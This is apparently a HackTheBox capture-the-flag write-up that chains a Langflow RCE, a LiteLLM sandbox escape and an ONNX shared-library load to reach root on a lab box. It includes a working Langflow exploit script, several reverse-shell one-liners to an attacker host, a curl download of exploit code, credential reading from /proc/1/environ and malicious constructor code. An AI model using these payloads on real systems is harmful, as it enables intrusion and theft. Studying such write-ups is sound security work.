# Spindle — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-AI%20%7C%20Langflow%20%7C%20LiteLLM%20%7C%20ONNX%20%7C%20Docker%20Escape-red)
![Status](https://img.shields.io/badge/Status-Retired-lightgrey)

---

## Overview

Spindle is an **Easy** Linux box built around a modern **AI/LLM infrastructure stack** — a Langflow workflow builder, a LiteLLM proxy/gateway, and an ONNX model-loading pipeline. The exploit chain abuses trust boundaries between these services to go from unauthenticated access to full host root:

```
Langflow 1.10.0 (auto-login enabled) → CVE-2026-9198 (unauthenticated RCE)
  └─► shell inside Docker container (user)
        └─► /proc/1/environ leaks OPENAI_API_KEY → LiteLLM on host (172.17.0.1:4000)
              └─► CVE-2026-40217 (Guardrail sandbox escape) → RCE as litellm on host
                    └─► user flag
                          └─► writable ONNX model manifest + systemd watcher
                                └─► dlopen() malicious .so → root flag
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="spindle.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # Langflow reverse shell port
export LPORT2="5555"                  # LiteLLM host shell port
export LPORT3="4446"                  # root shell port (optional)
```

---

## 1. Recon

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
nmap -p- --min-rate=1000 -Pn "$TARGET_IP"
```

Two ports are open:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
```

Only **SSH** and **HTTP**. The web service redirects to `spindle.htb`, which runs a **Langflow** instance — an open-source visual builder for AI workflows.

Directory enumeration reveals an open, unauthenticated API:

```bash
dirsearch -u "http://$HOST/"
```

```text
/docs    → Langflow 1.10.0
/redoc   → ReDoc 2.5.4
```

---

## 2. Initial Access — CVE-2026-9198 (Langflow RCE)

**CVE-2026-9198** is an unauthenticated RCE in Langflow 1.0.0 through 1.10.0. It is a chain of two smaller issues[reference:0]:

1. **`/api/v1/auto_login`** — with `LANGFLOW_AUTO_LOGIN=True` (the default), this endpoint hands out a valid **SUPERUSER token** to anyone who asks, no credentials required.
2. **`/api/v1/validate/code`** — this endpoint takes a snippet of Python "component" code and runs it through Python's `exec()` to validate it. Because Python evaluates **default function arguments at definition time**, you can smuggle a command execution call into a `def` statement's default argument, and it runs immediately when the code is parsed — no need to actually call the function.

### 2.1 — Exploit Script

```python
# exploit.py
import argparse
from requests import get, post

def stage1(base_url: str) -> str:
    resp = get(base_url + '/api/v1/auto_login')
    return resp.json()['access_token']

def stage2(base_url: str, token: str, cmd: str):
    headers = {'Authorization': f'Bearer {token}'}
    data = {"code": (
        "\ndef exploit(\n"
        "    _=( lambda r: (_ for _ in ())"
        ".throw(Exception(f\"{r.stdout}{r.stderr}\")) )(\n"
        "        __import__('subprocess').run(%r, shell=True, "
        "capture_output=True, text=True)\n"
        "    )\n"
        "):\n"
        "    pass\n"
    ) % cmd}
    resp = post(base_url + '/api/v1/validate/code',
                headers=headers, json=data)
    print(resp.json())

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('-u', '--url', required=True)
    parser.add_argument('-c', '--command', required=True)
    args = parser.parse_args()
    token = stage1(args.url)
    stage2(args.url, token, args.command)

main()
```

> **Key detail:** use `%r` (Python's `repr()`) instead of `%s` to insert the command into the generated code. If you naively wrap the command in hardcoded quotes, any reverse shell one-liner containing a quote (`bash -c '...'`) will break the generated Python syntax. `%r` escapes it correctly[reference:1].

### 2.2 — Getting a Shell

Start a listener:

```bash
nc -nvlp "$LPORT"
```

Run the exploit:

```bash
python3 exploit.py -u "http://$HOST" -c "bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'"
```

```text
user@spindle:~$ id
uid=1000(user) gid=1000(user) groups=1000(user)
```

> We are now inside a **Docker container** running Langflow, as the `user` account[reference:2].

---

## 3. Credential Hunting Inside the Container

Langflow stores state under `/app/data/.cache/langflow/` and in a local SQLite database:

```bash
find /app/data -type f
```

Two things stand out:

- `/app/data/.cache/langflow/secret_key` — the Fernet key Langflow uses to encrypt stored credentials.
- `/app/.venv/lib/python3.14/site-packages/langflow/langflow.db` — the app's SQLite database, including a `variable` table with an encrypted `OPENAI_API_KEY`[reference:3].

> **Lesson learned:** don't reimplement crypto by hand. Our first instinct was to manually reproduce Langflow's Fernet-key derivation (base64 padding, SHA-256 hashing, legacy PRNG tricks) to decrypt the stored key. All three attempts failed with `InvalidToken`. The better approach: use the application's own code, running in the same Python virtual environment, to do the decryption for you.

```bash
python3 -c "
from langflow.services.auth.utils import decrypt_api_key
from langflow.services.deps import get_settings_service
settings_service = get_settings_service()
ciphertext = '<the encrypted value from the DB>'
print(decrypt_api_key(ciphertext, settings_service))
"
```

This still returned the ciphertext unchanged — meaning Langflow's own decrypt function silently failed internally too. That told us this particular credential was a red herring / stale leftover, not the intended path[reference:4].

The real credential was sitting in plain sight the whole time:

```bash
cat /proc/1/environ | tr '\0' '\n'
```

```text
OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
OPENAI_API_BASE=http://172.17.0.1:4000/v1
```

> **Takeaway:** when a decryption or credential-reversal path keeps failing despite being structurally correct, step back — the environment itself may already hand you the answer[reference:5].

---

## 4. Discovering the Internal AI Gateway (LiteLLM)

The `OPENAI_API_BASE` pointing to `172.17.0.1:4000` is the real clue. `172.17.0.1` is Docker's default bridge gateway — meaning there is a service running on the **Docker host itself**, not inside our container, and Langflow was configured to send all its "OpenAI" requests there instead of to the real OpenAI API[reference:6].

We also found this by digging through Langflow's stored flows (its visual pipelines), looking at the ones that didn't look like default templates:

```bash
python3 -c "
import sqlite3
conn = sqlite3.connect('/app/.venv/lib/python3.14/site-packages/langflow/langflow.db')
cur = conn.cursor()
cur.execute(\"SELECT name, data FROM flow WHERE name LIKE 'Spindle%';\")
"
```

Inside one of the custom "Spindle" flows, an OpenAI-model component had:

```text
openai_api_base.value: http://172.17.0.1:4000/v1
```

Confirmed reachable:

```bash
curl -s http://172.17.0.1:4000/ | head
```

```text
LiteLLM Swagger UI
```

LiteLLM is a popular open-source proxy/gateway that lets you talk to many different LLM providers through one unified OpenAI-compatible API[reference:7].

---

## 5. Foothold on Host — CVE-2026-40217 (LiteLLM Guardrail Sandbox Escape)

### 5.1 — The Vulnerability

LiteLLM exposes a `/guardrails/test_custom_code` endpoint that accepts a guardrail definition and executes it inside a sandbox for testing. The sandbox is a Python-based filter that uses **regex denylists** to block dangerous operations (like `os`, `subprocess`, `eval`).

**CVE-2026-40217** is a **sandbox escape** in LiteLLM versions **1.81.8 through 1.83.10** (fixed in 1.83.11)[reference:8]. The bypass leverages **Python bytecode manipulation** to circumvent the regex-based restrictions. The attacker submits a guardrail with custom code that, when executed, escapes the sandbox and runs commands with the privileges of the **LiteLLM process** — which in the default Docker image is **root**[reference:9].

> **Key insight:** regex-based denylists are fundamentally insufficient for securing a dynamic language. RestrictedPython (adopted in the fix) works at the compilation stage instead of on raw text, closing the class of bypass demonstrated[reference:10].

### 5.2 — The Master Key

We already have the LiteLLM master key from `/proc/1/environ`:

```text
LITELLM_MASTER_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
```

(Interesting detail: this was the **same value** as the "OpenAI" API key — LiteLLM was reusing its master key as the pass-through credential for the model[reference:11].)

### 5.3 — Exploit — Getting a Shell as litellm

A public PoC for CVE-2026-40217 is available. Transfer it into the container and run it:

```bash
# On Kali — serve the PoC directory
tar -czf exploit.tar.gz CVE-2026-40217-PoC/
python3 -m http.server 8000

# On target (inside the Langflow container)
curl http://$LHOST:8000/exploit.tar.gz -o exploit.tar.gz
tar -xzf exploit.tar.gz
cd CVE-2026-40217-PoC
```

Start a listener:

```bash
nc -nvlp "$LPORT2"
```

Run the exploit against the LiteLLM gateway on the host:

```bash
python3 exploit/exploit.py \
  --target "http://172.17.0.1:4000" \
  --key "$OPENAI_API_KEY" \
  --cmd "bash -c 'exec /bin/bash -i &>/dev/tcp/$LHOST/$LPORT2 <&1'"
```

> Note: the command-line flags require **two hyphens** (`--target`, `--key`, `--cmd`)[reference:12].

This popped a shell as **`litellm`**, and critically, the hostname changed from the Docker container ID to **`spindle`** — we had pivoted out of the Langflow container and onto the actual host.

```text
litellm@spindle:~$ whoami && hostname
litellm
spindle
```

---

## 6. User Flag

```bash
cat /home/litellm/user.txt
```

```text
<USER_FLAG>
```

---

## 7. Privilege Escalation — ONNX Custom Operator Injection

With a foothold as `litellm` on the host, we looked for a privileged process to attack:

```bash
find / -iname "*onnx*" 2>/dev/null
```

```text
/opt/spindle/model-loader/
```

### 7.1 — Understanding the Mechanism

The model loader (`/opt/spindle/model-loader/load_model.py`) reads a `manifest.json` and registers custom operators:

```python
manifest = json.loads(MANIFEST.read_text())
options = ort.SessionOptions()
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    options.register_custom_ops_library(str(library))
session = ort.InferenceSession(str(model_path), sess_options=options, ...)
```

`register_custom_ops_library()` is a legitimate ONNX Runtime feature that lets you extend the runtime with custom operators implemented in a native shared library (`.so`). Internally, it calls **`dlopen()`** on the path you give it. Any code in that library's **constructor function** runs immediately when the library is loaded — **before any inference even happens**[reference:13].

The path-traversal check (`inside(library)`) only stops you from escaping the model's own folder — it does nothing to validate what's inside the file.

### 7.2 — Who Owns the Files, and Who Runs the Loader

```bash
ls -la /var/lib/spindle/models/current/
# all files owned by litellm:litellm — we can write here!
```

```bash
cat /etc/systemd/system/spindle-model-server.service
```

```ini
[Service]
Type=simple
User=root
ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

The model server runs as **root**. And a companion systemd path unit watches the manifest for changes:

```bash
cat /etc/systemd/system/spindle-model-loader.path
```

```ini
[Path]
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service
```

```bash
cat /etc/systemd/system/spindle-model-loader.service
```

```ini
[Service]
Type=oneshot
ExecStart=/bin/systemctl restart spindle-model-server.service
```

**The chain is:**

1. We (as `litellm`) own the model directory and can edit `manifest.json`.
2. Any edit to `manifest.json` is detected by the `.path` unit.
3. That triggers a restart of `spindle-model-server.service`.
4. The restarted service runs as **root**, reads our `manifest.json`, and calls `dlopen()` on whatever `.so` file we listed under `custom_ops`.
5. Our native code runs as **root**, at library-load time[reference:14].

### 7.3 — Building the Exploit

```c
// evil.c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void pwn() {
    setuid(0);
    setgid(0);
    system("bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT3> 0>&1' &");
}
```

> `__attribute__((constructor))` makes this function run automatically as soon as the shared library is loaded into memory — we don't need the ONNX runtime to ever actually call our "custom operator"[reference:15].

Compile and place the library:

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/evil.so evil.c
```

Then trigger the reload by pointing the manifest at it:

```bash
python3 -c "
import json
path = '/var/lib/spindle/models/current/manifest.json'
with open(path) as f:
    manifest = json.load(f)
manifest['custom_ops'] = ['evil.so']
with open(path, 'w') as f:
    json.dump(manifest, f, indent=2)
"
```

Start a listener:

```bash
nc -nvlp "$LPORT3"
```

> Wait for the manifest reload to trigger — the shell pops as **root**.

```text
root@spindle:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> **A practical gotcha: `nosuid` and `/tmp`**
>
> Our first attempt tried to drop a SUID copy of `bash` in `/tmp` for later reuse. It silently failed — `/tmp` is commonly mounted with the `nosuid` option, which makes the kernel ignore the SUID bit entirely on any binary stored there, no matter its permissions.
>
> **The fix:** don't rely on a persistent SUID binary at all. Since the constructor function executes while already running as root, just do the privileged action directly and completely inside it — read the flag, open a reverse shell, whatever you need — rather than trying to leave behind an escalation mechanism for later[reference:16].

### 7.4 — A Simpler First Pass: Just Read the Flag

Before reaching for a full reverse shell, it's worth trying the simplest possible payload first — one that proves the primitive works and gets you the win with the fewest moving parts. Since the constructor function already runs as root, it doesn't need a shell at all to read a root-only file; it can just copy that file somewhere the lower-privileged user can read it:

```c
// evil.c — simpler version
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void pwn() {
    setuid(0);
    setgid(0);
    system("cat /root/root.txt > /var/lib/spindle/models/current/root_flag.txt 2>&1");
    system("chmod 644 /var/lib/spindle/models/current/root_flag.txt");
}
```

Compile and trigger exactly as before:

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/evil.so evil.c
python3 -c "
import json
path = '/var/lib/spindle/models/current/manifest.json'
with open(path) as f:
    manifest = json.load(f)
manifest['custom_ops'] = ['evil.so']
with open(path, 'w') as f:
    json.dump(manifest, f, indent=2)
"
sleep 3
cat /var/lib/spindle/models/current/root_flag.txt
```

This is a nice way to confirm the exploit chain end-to-end in seconds[reference:17].

---

## 8. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 9. Lessons Learned

- **AI infrastructure is still infrastructure.** Langflow, LiteLLM, and ONNX Runtime all have the same security fundamentals as any other software — but they are often deployed with defaults that assume a trusted network.
- **Auto-login is an authentication bypass.** `LANGFLOW_AUTO_LOGIN=True` handed out a SUPERUSER token to anyone who asked. Never expose development defaults to a network[reference:18].
- **Default function arguments execute at definition time.** Python evaluates `def f(x=os.system(...))` when the module is loaded, not when `f` is called. Code validators that `exec()` user input must account for this[reference:19].
- **Credentials in `/proc/1/environ` are readable by any user in the container.** Environment variables are not a secure secret store — `OPENAI_API_KEY` and `LITELLM_MASTER_KEY` were both sitting in plaintext.
- **Regex-based sandboxes are bypassable.** CVE-2026-40217 demonstrates that text-based denylists cannot secure a dynamic language. Bytecode manipulation defeats regex filters; compilation-stage restrictions (like RestrictedPython) are the correct approach[reference:20].
- **Internal services on `172.17.0.1` are reachable from Docker containers.** The Docker bridge gateway exposes host services — LiteLLM was listening on port 4000 and accepted the leaked API key.
- **ONNX custom operator loading is a native code execution vector.** `dlopen()` on a user-writable `.so` file — combined with a root systemd watcher — is a straightforward privilege escalation path.
- **`nosuid` on `/tmp` defeats SUID persistence.** When your root payload runs inside a constructor, do the privileged action directly — don't try to leave a SUID binary behind.
- **The box name is a hint.** `Spindle` → the ONNX model-loading pipeline → the systemd watcher that "spins" the model server.

---
